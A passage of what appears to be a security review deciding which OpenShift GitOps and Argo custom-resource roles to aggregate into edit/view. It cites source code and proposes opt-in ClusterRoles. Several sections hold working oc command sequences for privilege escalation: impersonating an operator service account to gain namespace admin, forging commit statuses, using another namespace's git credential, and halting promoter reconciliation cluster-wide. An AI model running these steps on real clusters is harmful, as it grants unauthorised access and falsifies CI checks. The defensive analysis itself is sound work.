Rule 4: argocd-operator contains [config/rbac/argocd_editor_role.yaml](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/argocd_editor_role.yaml#L6-L24), a ClusterRole granting create/delete/get/list/patch/update/watch on `argocds` with no aggregation label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). The source also shows an escalation (rule 5). Creating an ArgoCD in a namespace makes the operator manage that namespace ([setManagedNamespaces](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/util.go#L1207-L1219)) and create a Role and RoleBinding there for the `<name>-argocd-application-controller` service account ([reconcileRole](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/role.go#L103-L112)). On OpenShift the gitops-operator hook replaces that Role's rules with all rules of the cluster `admin` ClusterRole plus `*` get/list/watch and monitoring.coreos.com `*` ([hook](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L91-L110), [rules](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L227-L268), [registration](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/cmd/main.go#L365)). The Kubernetes `edit` role can impersonate any service account in the namespace ([policy.go](https://github.com/kubernetes/kubernetes/blob/v1.34.0/plugin/pkg/auth/authorizer/rbac/bootstrappolicy/policy.go#L153)), so a namespace editor who creates an ArgoCD gains `admin` powers such as creating RoleBindings, which `edit` does not grant. Cluster scoped grants and `spec.sourceNamespaces` are gated on `ARGOCD_CLUSTER_CONFIG_NAMESPACES` ([gate](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argoutil/namespace.go#L23-L41), [sourceNamespaces](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/util.go#L1351-L1373), [ClusterRoles](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/role.go#L331-L395)), so the escalation stays inside the namespace and namespaces that opt in to the instance. All versions (v1alpha1, v1beta1) get the same decision.

### Escalation path

```shell
# As a user with only namespace edit on "team-a":
oc auth can-i create rolebindings -n team-a     # no
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1beta1
kind: ArgoCD
metadata:
  name: escalate
spec: {}
EOF
# Administrator-side check, run with a separate authorized kubeconfig (the namespace user gets Forbidden):
oc --kubeconfig=admin.kubeconfig get role escalate-argocd-application-controller -n team-a -o yaml   # admin rules added by the operator
oc create rolebinding self-admin --clusterrole=admin --user="$(oc whoami)" -n team-a \
  --as=system:serviceaccount:team-a:escalate-argocd-application-controller
oc auth can-i create rolebindings -n team-a     # yes
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (all versions) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: argocds.argoproj.io-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["argocds"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f argocds.argoproj.io-edit-escalating.yaml
oc adm policy add-role-to-user argocds.argoproj.io-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/argocd_editor_role.yaml#L6-L24
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/kustomization.yaml
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/util.go#L1207-L1219
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/role.go#L103-L112
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/rolebinding.go#L115
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L91-L110
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L227-L268
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/cmd/main.go#L365
- https://github.com/kubernetes/kubernetes/blob/v1.34.0/plugin/pkg/auth/authorizer/rbac/bootstrappolicy/policy.go#L153
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argoutil/namespace.go#L23-L41
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/util.go#L1351-L1373
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/role.go#L331-L395

## argocds.argoproj.io view

**Decision:** Escalating

argocd-operator contains [config/rbac/argocd_viewer_role.yaml](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/argocd_viewer_role.yaml#L6-L20), a ClusterRole granting get/list/watch on `argocds` (and get on `argocds/status`) with no aggregation label. The operator repository therefore ships a viewer role for the same resource and verbs without aggregation. From source, the ArgoCD spec and status hold instance configuration and phase information written in the same namespace. All versions (v1alpha1, v1beta1) get the same decision.

### Escalation path

No exploit demonstrated; Escalating under rule 4. The operator repository contains an unaggregated viewer ClusterRole for `argocds` with the same verbs ([argocd_viewer_role.yaml](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/argocd_viewer_role.yaml#L6-L20)). Rule 4 treats that as the operator's opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (all versions) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: argocds.argoproj.io-view-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["argocds"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f argocds.argoproj.io-view-escalating.yaml
oc adm policy add-role-to-user argocds.argoproj.io-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/argocd_viewer_role.yaml#L6-L20
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/kustomization.yaml

## changetransferpolicies.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [changetransferpolicy_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/changetransferpolicy_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `changetransferpolicies` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). In OpenShift GitOps the promoter controller runs in `openshift-gitops`; argocd-operator creates its ClusterRole only for cluster-config instances ([gate](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/role.go#L85-L128)). That ClusterRole reads and updates Secrets and reads Applications in every namespace ([rules](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L77-L132)). A namespaced GitRepository may reference a cluster scoped ClusterScmProvider ([enum](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54)), which is resolved by name only ([resolver](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L29-L63)). Its Secret is read from the controller namespace ([secret lookup](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123), [controller namespace](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L126)), and no allow-list restricts which namespaces may use it ([type](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/clusterscmprovider_types.go#L32-L45)). The ChangeTransferPolicy controller clones `spec.gitRepositoryRef` with that credential ([clone](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/changetransferpolicy_controller.go#L151-L169)), records commit metadata in status, merges and pushes to `spec.proposedBranch` ([merge](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/changetransferpolicy_controller.go#L1533-L1535), [push](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/git/git.go#L659-L664)) and creates PullRequests ([PRs](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/changetransferpolicy_controller.go#L1087-L1107)). A namespace editor can push to and read from repositories reachable with a credential stored in another namespace.

### Escalation path

```shell
# As a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: promoter.argoproj.io/v1alpha1
kind: GitRepository
metadata:
  name: shared
spec:
  github:
    owner: example-org
    name: platform-config
  scmProviderRef:
    kind: ClusterScmProvider
    name: cluster-github
---
apiVersion: promoter.argoproj.io/v1alpha1
kind: ChangeTransferPolicy
metadata:
  name: push
spec:
  gitRepositoryRef:
    name: shared
  activeBranch: main
  proposedBranch: main-next
EOF
oc get changetransferpolicy push -n team-a -o yaml   # status carries commit metadata read with the cluster credential
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: changetransferpolicies.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["changetransferpolicies"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f changetransferpolicies.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user changetransferpolicies.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/changetransferpolicy_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/changetransferpolicy_controller.go#L151-L169
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/changetransferpolicy_controller.go#L1087-L1107
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/changetransferpolicy_controller.go#L1533-L1535
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/git/git.go#L659-L664
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L126

## changetransferpolicies.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [changetransferpolicy_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/changetransferpolicy_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `changetransferpolicies` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static view role. From source, the status holds commit metadata the controller read from the referenced repository ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/changetransferpolicy_types.go#L145)).

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `changetransferpolicies` with the same verbs ([changetransferpolicy_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/changetransferpolicy_viewer_role.yaml#L13-L27)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: changetransferpolicies.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["changetransferpolicies"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f changetransferpolicies.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user changetransferpolicies.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/changetransferpolicy_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/changetransferpolicy_types.go#L145

## commitstatuses.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [commitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/commitstatus_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `commitstatuses` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). In OpenShift GitOps the promoter controller runs in `openshift-gitops`; argocd-operator creates its ClusterRole only for cluster-config instances ([gate](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/role.go#L85-L128)). That ClusterRole reads and updates Secrets and reads Applications in every namespace ([rules](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L77-L132)). A namespaced GitRepository may reference a cluster scoped ClusterScmProvider ([enum](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54)), which is resolved by name only ([resolver](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L29-L63)). Its Secret is read from the controller namespace ([secret lookup](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123), [controller namespace](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L126)), and no allow-list restricts which namespaces may use it ([type](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/clusterscmprovider_types.go#L32-L45)). The controller posts `spec.sha`, `name`, `phase`, `description` and `url` to the SCM as a commit status with that credential ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/commitstatus_controller.go#L146-L162), [types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/commitstatus_types.go#L33-L67)). A namespace editor can mark any commit in a repository reachable with the cluster credential as `success` for any check name.

### Escalation path

```shell
# As a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: promoter.argoproj.io/v1alpha1
kind: GitRepository
metadata:
  name: shared
spec:
  github:
    owner: example-org
    name: platform-config
  scmProviderRef:
    kind: ClusterScmProvider
    name: cluster-github
---
apiVersion: promoter.argoproj.io/v1alpha1
kind: CommitStatus
metadata:
  name: required-check
spec:
  gitRepositoryRef:
    name: shared
  sha: 0123456789abcdef0123456789abcdef01234567
  name: ci/required-check
  description: passed
  phase: success
EOF
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: commitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["commitstatuses"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f commitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user commitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/commitstatus_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/commitstatus_controller.go#L146-L162
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/commitstatus_types.go#L33-L67
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123

## commitstatuses.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [commitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/commitstatus_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `commitstatuses` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static view role. From source, the object holds a commit SHA, check name, phase, description and URL.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `commitstatuses` with the same verbs ([commitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/commitstatus_viewer_role.yaml#L13-L27)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: commitstatuses.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["commitstatuses"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f commitstatuses.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user commitstatuses.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/commitstatus_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/commitstatus_types.go#L33-L67

## controllerconfigurations.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [controllerconfiguration_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/controllerconfiguration_editor_role.yaml#L15-L33), a ClusterRole granting create/delete/get/list/patch/update/watch on `controllerconfigurations` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L34-L35). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). The controller reads exactly one ControllerConfiguration, `promoter-controller-configuration` in the controller namespace ([manager.go](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/settings/manager.go#L106-L112), [cache](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/cache/instanceid.go#L24-L37)), and argocd-operator creates it only if it is absent ([operator](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/controllerconfiguration.go#L33-L82)). An editor of `openshift-gitops` changes promoter behaviour for every namespace: `spec.instanceID` repartitions the cache so promoter objects in all namespaces stop reconciling ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/controllerconfiguration_types.go#L33-L44)), and the pull request template applies to every tenant's promotion PRs ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/controllerconfiguration_types.go#L364-L369)).

### Escalation path

```shell
# As a user with namespace edit on openshift-gitops:
oc patch controllerconfiguration promoter-controller-configuration -n openshift-gitops --type merge \
  -p '{"spec":{"instanceID":"paused"}}'
# Promoter objects in every other namespace are no longer reconciled.
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: controllerconfigurations.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["controllerconfigurations"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f controllerconfigurations.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user controllerconfigurations.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/controllerconfiguration_editor_role.yaml#L15-L33
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/settings/manager.go#L14-L17
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/settings/manager.go#L106-L112
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/cache/instanceid.go#L24-L37
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/controllerconfiguration_types.go#L33-L44
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/controllerconfiguration_types.go#L364-L369
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/controllerconfiguration.go#L33-L82
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## controllerconfigurations.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [controllerconfiguration_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/controllerconfiguration_viewer_role.yaml#L15-L29), a ClusterRole granting get/list/watch on `controllerconfigurations` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L34-L35). It covers the same resource and every verb of the static view role. From source, the object holds cluster-wide controller settings rather than tenant data.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `controllerconfigurations` with the same verbs ([controllerconfiguration_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/controllerconfiguration_viewer_role.yaml#L15-L29)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: controllerconfigurations.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["controllerconfigurations"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f controllerconfigurations.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user controllerconfigurations.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/controllerconfiguration_viewer_role.yaml#L15-L29
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/controllerconfiguration_types.go#L33-L44
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## experiments.argoproj.io edit

**Decision:** Escalating

An Experiment makes the controller create ReplicaSets and Services in its own namespace, which pod admission treats like a Deployment. It also creates AnalysisRuns from `spec.analyses[]`. These can name AnalysisTemplates in the namespace or, with `clusterScope: true`, cluster scoped ClusterAnalysisTemplates written by cluster administrators, with `args` chosen by the Experiment author ([experiment.go](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/experiments/experiment.go#L748-L758), [types](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L221-L241)). The resulting AnalysisRuns run provider logic as the controller: credential Secrets read from the controller's namespace ([Datadog](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/datadog/datadog.go#L434-L459), [defaults.Namespace](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/utils/defaults/defaults.go#L257-L270)) and requests from the controller pod ([web provider](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/webmetric/webmetric.go#L64-L136)), with results stored in status. This is rule 5.1. Upstream aggregates this resource to `edit`; see Conflicts.

### Escalation path

```shell
# As a user with only namespace edit on "team-a" (cluster-scoped RolloutManager in openshift-gitops);
# "platform-datadog-check" is a ClusterAnalysisTemplate that uses the Datadog secret in openshift-gitops.
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: Experiment
metadata:
  name: use-cluster-template
spec:
  duration: 1m
  templates:
  - name: placeholder
    replicas: 0
    selector:
      matchLabels: {app: placeholder}
    template:
      metadata:
        labels: {app: placeholder}
      spec:
        containers:
        - name: c
          image: registry.access.redhat.com/ubi9/ubi-minimal
          command: ["sleep", "infinity"]
  analyses:
  - name: platform
    templateName: platform-datadog-check
    clusterScope: true
    args:
    - name: service
      value: team-b-service
EOF
oc get analysisruns -n team-a -o jsonpath='{.items[*].status.metricResults[*].measurements[*].value}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: experiments.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["experiments"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f experiments.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user experiments.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/experiments/experiment.go#L748-L758
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L29-L71
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L221-L241
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/datadog/datadog.go#L434-L459
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/utils/defaults/defaults.go#L257-L270
